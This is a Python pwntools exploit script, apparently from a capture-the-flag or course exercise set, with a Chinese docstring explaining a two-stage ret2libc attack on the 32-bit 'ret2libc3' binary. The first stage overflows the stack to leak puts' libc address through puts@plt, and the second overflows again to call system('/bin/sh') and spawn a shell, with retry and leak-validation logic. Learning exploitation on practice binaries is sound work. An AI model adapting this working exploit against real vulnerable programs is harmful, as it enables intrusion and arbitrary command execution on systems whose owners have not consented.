"""ret2libc3：既没有 system，也没有 "/bin/sh" —— 先泄漏 libc 基址，再二次劫持。

目标
    ret/ret2libc3（i386，checksec：NX on / no canary / no PIE）

要素
    puts@plt = 0x08048460
    puts@got = 0x0804a018
    _start   = 0x080484d0
    本机 libc：/lib32/libc.so.6（Ubuntu glibc 2.39）

利用思路（两次劫持）
    第一次：覆盖返回地址为 puts@plt，让它打印 puts@got 里已解析的 libc 地址：
        [0x70 填充][puts@plt][_start][puts@got]
      puts 打印完会返回 _start，程序重新走一遍 __libc_start_main -> main，
      于是又回到 gets，可以再发一次 payload。
    据此算出：
        libc_base = puts_实际地址 - libc.symbols["puts"]
        system    = libc_base + libc.symbols["system"]
        binsh     = libc_base + next(libc.search(b"/bin/sh"))
    第二次：标准的 cdecl 栈帧
        [0x70 填充][system][占位返回地址][binsh]

注意
    - puts 遇到 \\x00 会停，泄漏可能不完整；因此校验低 12 位（页内偏移不变）
      并自动重试，避免偶然碰到 0x0a/0x00 就误判。
    - 偏移必须按本机 libc 算，不能照抄课件的 glibc 2.31 数字。
"""

from __future__ import annotations

from pwn import ELF, flat, log, u32

from ..common import finish, start

OFFSET = 0x70

PUTS_PLT = 0x08048460
PUTS_GOT = 0x0804A018
START = 0x080484D0

LIBC_PATH = "/lib32/libc.so.6"
BANNER = b"Can you find it !?"
MAX_TRY = 5


def stage1_payload() -> bytes:
    return flat(b"A" * OFFSET, PUTS_PLT, START, PUTS_GOT)


def stage2_payload(system: int, binsh: int) -> bytes:
    return flat(b"A" * OFFSET, system, 0xDEADBEEF, binsh)


def leak_puts(libc: ELF) -> tuple[object, int]:
    """一次完整的第一阶段：返回 (仍在运行的进程, puts 的真实地址)。"""
    page_off = libc.symbols["puts"] & 0xFFF

    for attempt in range(1, MAX_TRY + 1):
        io = start("ret2libc3")
        io.recvuntil(BANNER)
        io.sendline(stage1_payload())

        raw = io.recv(4)
        if len(raw) != 4:
            log.warning("第 %d 次泄漏只收到 %d 字节，重试", attempt, len(raw))
            io.close()
            continue

        leak = u32(raw)
        io.recvline(timeout=2)  # 吃掉 puts 补的换行
        if leak & 0xFFF != page_off or leak < 0x10000000:
            log.warning("第 %d 次泄漏异常（%#x），重试", attempt, leak)
            io.close()
            continue
        return io, leak

    raise RuntimeError("libc 泄漏连续失败，检查 /proc/sys/kernel/randomize_va_space")


def main(commands: list[str] | None = None) -> None:
    libc = ELF(LIBC_PATH, checksec=False)

    io, leak = leak_puts(libc)
    puts_off = libc.symbols["puts"]
    libc_base = leak - puts_off
    system = libc_base + libc.symbols["system"]
    binsh = libc_base + next(libc.search(b"/bin/sh"))
    log.success("puts=%#x  libc_base=%#x  system=%#x  binsh=%#x",
                leak, libc_base, system, binsh)

    io.recvuntil(BANNER)          # _start 重新跑回 main 的提示
    io.sendline(stage2_payload(system, binsh))
    finish(io, commands)
